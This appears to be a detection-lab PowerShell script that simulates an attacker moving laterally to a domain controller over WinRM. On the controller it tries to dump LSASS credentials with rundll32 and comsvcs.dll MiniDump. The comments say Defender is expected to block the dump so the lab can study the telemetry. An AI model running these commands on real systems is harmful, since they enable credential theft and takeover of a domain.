<#
.SYNOPSIS
    Scenario 05 - lateral movement to the DC over WinRM + an LSASS dump attempt.

.DESCRIPTION
    Run this from the client (the attacker's foothold), as the compromised admin.
    It opens a PowerShell Remoting session to the domain controller and, inside
    that session, tries to dump LSASS with the signed, built-in comsvcs.dll.

    On a stock Server 2025 DC with Defender on, the dump does NOT succeed:
    Defender flags the comsvcs MiniDump as HackTool:Win32/DumpLsass.H and removes
    it. That blocked outcome is the lesson - the Defender detection is the
    credential-access signal, not a successful dump.

    No real credentials leave the lab; the exercise is about the telemetry.

.NOTES
    If Test-WSMan fails against the DC, enable remoting on the DC (elevated):
        Enable-PSRemoting -Force
#>

param(
    # The DC to target.
    [string]$ComputerName = 'DC01',

    # The compromised admin account (must be admin on the DC).
    [string]$Credential = 'lab\labadmin'
)

$cred = Get-Credential $Credential          # prompts for the password

# 1) Lateral movement: open a remote session on the DC and run in it
Invoke-Command -ComputerName $ComputerName -Credential $cred -ScriptBlock {
    whoami
    hostname
    # 2) Credential access: dump LSASS with the signed, built-in comsvcs.dll
    $lsassPid = (Get-Process lsass).Id
    rundll32 C:\Windows\System32\comsvcs.dll MiniDump $lsassPid C:\Windows\Temp\lsass.dmp full
}
